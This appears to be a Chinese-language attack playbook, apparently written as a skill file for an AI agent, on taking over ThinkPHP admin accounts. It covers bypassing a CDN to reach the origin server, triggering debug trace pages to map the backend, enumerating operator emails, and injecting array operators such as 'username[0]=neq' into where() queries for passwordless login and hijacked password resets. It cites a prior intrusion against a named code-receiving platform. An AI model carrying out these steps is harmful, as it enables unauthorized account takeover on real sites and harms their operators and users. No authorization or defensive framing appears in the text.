# 替代路线：ThinkPHP 调试页测绘 + 查询条件数组篡改 → 后台账号接管

> 当同源没有可突破的兄弟站（本技能第 1~3 步走不通），但目标**开启了框架调试模式**时，
> 不需要任何文件读写权限也能拿后台：用报错页测绘后端结构，再对收参接口做「标量 → 数组」类型置换，
> 命中 `where()` 操作符改写即可免密登录任意账号 / 重置管理员口令。本条是 #953（接码平台 uu93.cn）实测沉淀。

## 适用前提

1. 目标为 ThinkPHP 5/6 的建站 / 接码 / SaaS 平台，前台是 SPA，主站控制器很少、没有 `/admin`。
2. 报错页会吐 think-trace 面板（`app_debug=true`），能读 docroot / 入口 / 路由 / 文件清单 / 拼装 SQL。
3. 登录、找回口令一类接口把请求值**原样**交给 `where()` 或查询构造器，未声明参数类型。
4. 域在 CDN 后，但可用证书 SAN / 非 CDN 段子域 / 历史 DNS 定位源站，并用 `Host` 头直连。

## 第 0 步：确认真实入口与前端类型（别被 `#/` 骗）

- 目标 URL 形如 `https://host/#/` 是 **hash 路由**：`#` 之后的路径**不会发给服务器**，打它等于打首页。
  真正的接口线索在 `/<前端目录>/assets/index-<hash>.js`：搜 `baseURL`、`axios`、请求路径、chunk 名
  （chunk 名常直接暴露 Dashboard / Api / CodeReceive 等视图）。
- 判 CDN 与找源站：
  ```text
  DoH:  curl -s "https://dns.google/resolve?name=<domain>&type=A"
  CT:   curl -s "https://crt.sh/?q=%25.<root>&output=json"
  兄弟：static/api 子域、证书里的内部名、历史 DNS
  ```
- 直连源站（HTTPS 要同时对齐 SNI 与 Host）：
  ```bash
  curl -sk --resolve <domain>:443:<origin-ip> https://<domain>/ -D -
  curl -sk -H "Host: <domain>" https://<origin-ip>/ -D -
  ```
- 判据：返回该站真实中文 JSON / 业务页面，而不是 nginx 默认页。
- **坑**：并发批量换 Host 会拿到「默认站 200 / 固定长度」的假响应；**顺序单发复测**为准。

## 第 1 步：主动触发 500，抓 trace 页

稳定触发源（挑最小代价的）：

- 请求未注册的 action；
- 给强类型参数塞错类型（`page[]=1`、数字路由传 `id=abc`）；
- 单入口 `api.php` 不带 `s` 参数。

**抓两份**：`/api.php` 与业务前缀（如 `/server/xxx`）——两者可能落到不同入口、不同文件集。

解析脚本（先剥 script/style，否则整页噪声淹没结果）：

```python
import re, sys
h = open(sys.argv[1], encoding="utf-8", errors="replace").read()
for m in re.findall(r"<h2[^>]*>(.*?)</h2>", h, re.S):
    print("PANEL:", re.sub(r"<[^>]+>", "", m).strip()[:80])
txt = re.sub(r"<script.*?</script>|<style.*?</style>", "", h, flags=re.S)
txt = re.sub(r"<[^>]+>", "\n", txt)
print("\n".join([l.strip() for l in txt.splitlines() if l.strip()][:200]))
```

四个面板按价值排序：

| 面板 | 取什么 |
|---|---|
| Request / 环境 | **docroot 绝对路径**、真实入口脚本（`public/api.php`）、PHP 版本 |
| Route | 前缀与 module/controller/action 的解析结果（判断单应用还是多模块） |
| SQL | **拼装后的完整 SQL**（判「参数是否进了 WHERE」的直接证据） |
| 文件清单 | 应用文件列表（常见 100+ 条），直接给出全部 controller 名 |

判据：拿到 docroot + 入口 + 100 条以上文件清单，结构图就算画完，可以停止路径穷举。

## 第 2 步：路由与前缀测绘（小心 nginx 前缀改写）

- 单应用模式：`api.php?s=<controller>/<action>`；业务前缀路由可能同样落到 `api.php`。
- **nginx 前缀改写陷阱**：任意 `/<任意段>/api/` 都可能返回与真实 `/server/api/` **完全相同**的 trace 页，
  `/<段>/server/` 返回同样的 12 字节空响应。用响应体长度/内容区分「改写真身」与「真实端点」，
  否则会把每个前缀都当成新面重复测一遍。
- 枚举范围用文件清单里的 controller 名收敛：每控制器 20~30 个动作足够。
  **反例（#953）**：以 `token:null` 会话对 6 个控制器跑了约 7800 条动作，只证实「就这 6 个控制器、没有管理面」，
  纯消耗；管理后台往往根本不在主站，而在独立子域（manage.* 之类，可能是更老的 ThinkPHP 实例）。

## 第 3 步：账号面测绘

- **注册接口是免费的邮箱存在性 oracle**：对已存在邮箱返回固定的「已注册」文案，可枚举运营方邮箱
  （admin/客服/运营前缀 @ 主域），再配合公开信息拼用户名候选。
- 登录 / 找回口令的**真实字段名**从 bundle 的请求模块取（`baseURL` + `/user/login` 之类），不要按页面中文猜。
- 先取一条**明确的失败基线**（状态码 + 响应体 + 长度），后面全靠它做差分。

## 第 4 步：类型置换 —— where() 的「值」被当成「操作符」

后端形如 `Db::name('user')->where(input('post.'))->find()`，或 `where(['username'=>$u,'password'=>$p])`
而 `$u/$p` 直接来自请求时，传数组即可把「字段 = 值」改写成「字段 <操作符> 值」。

一次只改一个字段、只改一个维度：

```text
基线   username=admin&password=x
A      username[]=admin
B      username[0]=eq&username[1]=admin
C      username[0]=neq&username[1]=__random__
D      password[0]=exp&password[1]=...
```

- 操作符候选：`eq neq gt egt lt elt like in notin between exp`。
  恒真/取首行首选 `neq`（`neq` 配随机串）；`exp` 在 5.x 可用、5.1 后半与 6.x 被移除，先试 `neq/eq`。
- **判据（三条同时成立才算命中）**：
  1. 基线失败 → 数组 payload 返回 200 + 会话/token；
  2. 换一个**不存在的用户名**仍失败（证明是操作符生效，不是「服务端忽略密码」）；
  3. trace 的 SQL 面板（或报错回显）能看到注入片段真的进了 WHERE 子句。
- **放大到任意账号**：
  - 登录处命中 → 换目标用户名（admin / 运营账号）直接免密登录；
  - 找回口令处命中 → 让查询条件匹配目标账号、但收件人 / 手机号仍是自己的 → 拿到重置码后改密。
  - #953 即由同一类 where 注入同时打通「任意账号免密登录」与「任意邮箱口令重置」。

## 第 5 步：交接与证据

一条 finding 写完整链，不要拆碎：

```text
1) 绕 CDN：直连源站 IP + Host: <domain>，响应与线上一致（贴 -D - 头）。
2) 结构：trace 页给出 docroot / 入口 public/api.php / N 个 controller，无管理控制器。
3) 注入：POST /<prefix>/user/login  标量 → 401；
        body username[0]=neq&username[1]=<rand> → 200 + token；
        同一 payload 换不存在用户名 → 401（反证）。
4) 身份：GET /api/user/profile 回显 role=admin / username=<目标>。
5) 影响：任意账号免密登录 + 任意邮箱口令重置 → 管理员后台接管。
```

保留原文：阴性基线响应、数组 payload 请求体、200 响应、profile 身份字段、SQL 面板片段。
报告里对真实口令 / token 打码，只留长度与结构。

## 常见失败与处理

| 现象 | 原因 | 处理 |
|---|---|---|
| 500 页没有面板 | `app_debug=false` | 转文件读（若有）、弱口令后台、或独立管理子域 |
| 数组参数 400 / 被强转成字符串 | 显式 `param(...,'trim')` 或双参数 `where('k',$v)` | 换 order/field/exp 注入面，或找二次注入 |
| `exp` 直接报错 | ThinkPHP 6 移除 exp | 改用 `eq/neq/in/between` |
| 登录命中但 profile 是匿名 | 拿到的是默认身份 | 换真实存在的账号名；`sub`/username 必须命中表内记录 |
| 任意 `/<段>/api/` 都 200 trace | nginx 前缀改写 | 用响应体长度/内容判真身，别把改写当新端点 |
| 页面乱码导致 grep 零命中 | GBK/GB2312 | 先按 `utf-8 / gbk / gb18030` 三码试解再下结论 |
| 复杂脚本一行写不下 | Bash 工具是 PowerShell 后端 | `Write` 落盘 `.py` → `python C:\绝对路径\x.py` |

## 失效条件

- `app_debug=false` 且无任何文件读 → 本方法的「结构测绘」半边失效，只剩盲测（收益骤降）。
- 所有收参接口都做了强类型化 / 查询绑定 / `VAR_FILTER` → 类型置换不可达，回到弱口令、独立管理子域、IDOR。
- 找回口令收件人由服务端从数据库记录取（不读请求值）→ 无法把重置码导向自己，只能做登录侧免密。
- 目标是无状态 JWT 且验签正确、也没有 where 注入面 → 本路线全断（走令牌线）。
